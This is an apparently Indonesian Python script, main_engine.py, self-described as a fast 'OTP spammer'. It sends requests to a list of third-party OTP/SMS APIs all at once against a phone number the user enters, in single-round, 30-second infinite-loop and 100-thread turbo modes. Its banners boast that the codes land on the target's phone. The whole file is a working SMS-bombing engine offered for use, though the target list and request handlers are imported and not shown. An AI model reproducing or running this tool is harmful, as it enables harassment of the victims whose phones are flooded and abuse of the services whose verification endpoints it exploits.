#!/usr/bin/env python3
# main_engine.py - OTP SPAMMER SUPER CEPAT
# SEMUA API DIKIRIM SEKALIGUS DALAM 1 EKSEKUSI
# Author: GILZZ

import time
import random
import threading
import signal
import sys
import requests
import json
import string
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from colorama import Fore, Style, init

from targets import TARGETS
from handlers import process_target
from utils import normalize, get_public_ip
from useragents import get_random_user_agent

init(autoreset=True)

stop_flag = False
global_callback = None

# ================================================================
# FUNGSI LOG
# ================================================================

def log_target(idx, total, name, status):
    with threading.Lock():
        if status == "SUCCESS":
            sym, col = "+", Fore.GREEN
        else:
            sym, col = "-", Fore.RED
        print(f"{col}[{sym}]{Style.RESET_ALL} ({idx}/{total}) {name}: {status}")
        
        if global_callback:
            try:
                global_callback(name, status, "")
            except:
                pass

# ================================================================
# SINGLE ROUND - KIRIM SEMUA API SEKALIGUS
# ================================================================

def run_single_round(threads=50, target=None, callback=None):
    """SINGLE ROUND - Semua API dikirim serentak dalam 1 eksekusi"""
    global stop_flag, global_callback
    stop_flag = False
    global_callback = callback
    
    total_apis = len(TARGETS)
    
    print(f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗
║  {Fore.WHITE}⚡ SINGLE ROUND - KIRIM SEMUA API SEKALIGUS{Fore.CYAN}           ║
║  {Fore.YELLOW}🚀 {total_apis} API dikirim serentak dengan {threads} threads{Fore.CYAN}  ║
║  {Fore.GREEN}⏱️  OTP LANGSUNG MASUK KE HP TARGET{Fore.CYAN}                   ║
╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
""")
    
    if target is None:
        target = input(f"{Fore.WHITE}📱 Nomor target (08xx): {Style.RESET_ALL}").strip()
    
    if not target:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Nomor tidak boleh kosong!")
        return False
    
    target62 = normalize(target)
    if not target62:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Format nomor tidak valid!")
        return False
    
    ip = get_public_ip()
    success_count = 0
    
    def signal_handler(sig, frame):
        global stop_flag
        stop_flag = True
        print(f"\n{Fore.YELLOW}[WARNING]{Style.RESET_ALL} Menghentikan proses...")
        raise KeyboardInterrupt
    
    original_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal_handler)
    
    start_time = time.time()
    
    try:
        # 🔥 KIRIM SEMUA API SEKALIGUS
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = {}
            for idx, api in enumerate(TARGETS, 1):
                if stop_flag:
                    break
                future = executor.submit(process_target, api, target62, ip, idx, total_apis)
                futures[future] = (idx, api.get('name', 'Unknown'))
            
            # 🔥 TUNGGU SEMUA SELESAI
            for future in as_completed(futures):
                if stop_flag:
                    for f in futures:
                        f.cancel()
                    break
                
                idx, name = futures[future]
                try:
                    if future.result(timeout=5):
                        success_count += 1
                        log_target(idx, total_apis, name, "SUCCESS")
                    else:
                        log_target(idx, total_apis, name, "FAIL")
                except:
                    log_target(idx, total_apis, name, "FAIL")
                    
    except KeyboardInterrupt:
        pass
    finally:
        signal.signal(signal.SIGINT, original_handler)
        global_callback = None
    
    elapsed = time.time() - start_time
    
    print(f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗
║  {Fore.GREEN}✅ SEMUA API SELESAI {Fore.CYAN}│ {Fore.YELLOW}Waktu: {elapsed:.1f} detik{Fore.CYAN}        ║
║  {Fore.GREEN}✅ Sukses: {success_count}/{total_apis} ({success_count/total_apis*100:.1f}%){Fore.CYAN}              ║
║  {Fore.GREEN}📱 OTP LANGSUNG MASUK KE HP TARGET{Fore.CYAN}                ║
╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
""")
    
    return success_count > 0

# ================================================================
# INFINITE LOOP - KIRIM SEMUA API SETIAP ROUND
# ================================================================

def run_infinite_loop(target=None, callback=None):
    """INFINITE LOOP - Kirim semua API setiap 30 detik"""
    global stop_flag, global_callback
    stop_flag = False
    global_callback = callback
    
    total_apis = len(TARGETS)
    
    print(f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗
║  {Fore.WHITE}🔄 INFINITE LOOP - KIRIM SEMUA API SETIAP ROUND{Fore.CYAN}        ║
║  {Fore.YELLOW}🚀 {total_apis} API dikirim serentak setiap 30 detik{Fore.CYAN}      ║
║  {Fore.GREEN}⏱️  OTP TERUS MASUK KE HP TARGET{Fore.CYAN}                    ║
╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
""")
    
    if target is None:
        target = input(f"{Fore.WHITE}📱 Nomor target (08xx): {Style.RESET_ALL}").strip()
    
    if not target:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Nomor tidak boleh kosong!")
        return False
    
    target62 = normalize(target)
    if not target62:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Format nomor tidak valid!")
        return False
    
    ip = get_public_ip()
    total_success, total_fail, round_count = 0, 0, 0
    
    def signal_handler(sig, frame):
        global stop_flag
        stop_flag = True
        print(f"\n{Fore.YELLOW}[WARNING]{Style.RESET_ALL} Menghentikan proses...")
        raise KeyboardInterrupt
    
    original_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal_handler)
    
    try:
        while not stop_flag:
            round_count += 1
            success_count = 0
            start_time = time.time()
            
            print(f"\n{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗")
            print(f"║  {Fore.WHITE}🔄 ROUND {round_count} - KIRIM SEMUA API{Fore.CYAN}                         ║")
            print(f"╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}")
            
            # 🔥 KIRIM SEMUA API SEKALIGUS
            with ThreadPoolExecutor(max_workers=50) as executor:
                futures = {}
                for idx, api in enumerate(TARGETS, 1):
                    if stop_flag:
                        break
                    future = executor.submit(process_target, api, target62, ip, idx, total_apis)
                    futures[future] = (idx, api.get('name', 'Unknown'))
                
                for future in as_completed(futures):
                    if stop_flag:
                        for f in futures:
                            f.cancel()
                        break
                    
                    idx, name = futures[future]
                    try:
                        if future.result(timeout=5):
                            success_count += 1
                            total_success += 1
                            log_target(idx, total_apis, name, "SUCCESS")
                        else:
                            total_fail += 1
                            log_target(idx, total_apis, name, "FAIL")
                    except:
                        total_fail += 1
                        log_target(idx, total_apis, name, "FAIL")
            
            if stop_flag:
                break
            
            elapsed = time.time() - start_time
            print(f"\n{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗")
            print(f"║  {Fore.GREEN}✅ ROUND {round_count} SELESAI {Fore.CYAN}│ {Fore.YELLOW}Waktu: {elapsed:.1f}s{Fore.CYAN}          ║")
            print(f"║  {Fore.GREEN}✅ Sukses: {success_count}/{total_apis}{Fore.CYAN}                       ║")
            print(f"║  {Fore.CYAN}📊 Total: {Fore.GREEN}SUCCESS: {total_success}{Fore.CYAN} │ {Fore.RED}FAIL: {total_fail}{Fore.CYAN}    ║")
            print(f"║  {Fore.YELLOW}⏳ Menunggu 30 detik...{Fore.CYAN}                                 ║")
            print(f"╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}")
            
            for _ in range(30):
                if stop_flag:
                    break
                time.sleep(1)
                
    except KeyboardInterrupt:
        pass
    finally:
        signal.signal(signal.SIGINT, original_handler)
        global_callback = None
    
    print(f"\n{Fore.CYAN}[INFO]{Style.RESET_ALL} Total: {Fore.GREEN}SUCCESS: {total_success}{Fore.CYAN} | {Fore.RED}FAIL: {total_fail}")
    return total_success > 0

# ================================================================
# TURBO MODE - KIRIM SEMUA API DENGAN 100 THREADS
# ================================================================

def run_turbo_mode(target=None, callback=None):
    """TURBO MODE - 100 threads, kirim semua API sekaligus"""
    global stop_flag, global_callback
    stop_flag = False
    global_callback = callback
    
    total_apis = len(TARGETS)
    
    print(f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗
║  {Fore.WHITE}⚡ TURBO MODE - KIRIM SEMUA API SEKALIGUS{Fore.CYAN}              ║
║  {Fore.YELLOW}🚀 {total_apis} API dikirim dengan 100 threads{Fore.CYAN}          ║
║  {Fore.GREEN}⏱️  PALING CEPAT - OTP LANGSUNG MASUK{Fore.CYAN}                ║
╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
""")
    
    if target is None:
        target = input(f"{Fore.WHITE}📱 Nomor target (08xx): {Style.RESET_ALL}").strip()
    
    if not target:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Nomor tidak boleh kosong!")
        return False
    
    target62 = normalize(target)
    if not target62:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Format nomor tidak valid!")
        return False
    
    ip = get_public_ip()
    success_count = 0
    
    def signal_handler(sig, frame):
        global stop_flag
        stop_flag = True
        print(f"\n{Fore.YELLOW}[WARNING]{Style.RESET_ALL} Menghentikan proses...")
        raise KeyboardInterrupt
    
    original_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal_handler)
    
    start_time = time.time()
    
    try:
        # 🔥🔥🔥 100 THREADS - SEMUA API SEKALIGUS
        with ThreadPoolExecutor(max_workers=100) as executor:
            futures = {}
            for idx, api in enumerate(TARGETS, 1):
                if stop_flag:
                    break
                future = executor.submit(process_target, api, target62, ip, idx, total_apis)
                futures[future] = (idx, api.get('name', 'Unknown'))
            
            for future in as_completed(futures):
                if stop_flag:
                    for f in futures:
                        f.cancel()
                    break
                
                idx, name = futures[future]
                try:
                    if future.result(timeout=5):
                        success_count += 1
                        log_target(idx, total_apis, name, "SUCCESS")
                    else:
                        log_target(idx, total_apis, name, "FAIL")
                except:
                    log_target(idx, total_apis, name, "FAIL")
                    
    except KeyboardInterrupt:
        pass
    finally:
        signal.signal(signal.SIGINT, original_handler)
        global_callback = None
    
    elapsed = time.time() - start_time
    
    print(f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗
║  {Fore.GREEN}✅ SEMUA API SELESAI {Fore.CYAN}│ {Fore.YELLOW}Waktu: {elapsed:.1f} detik{Fore.CYAN}        ║
║  {Fore.GREEN}✅ Sukses: {success_count}/{total_apis} ({success_count/total_apis*100:.1f}%){Fore.CYAN}              ║
║  {Fore.GREEN}📱 OTP LANGSUNG MASUK KE HP TARGET{Fore.CYAN}                ║
╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
""")
    
    return success_count > 0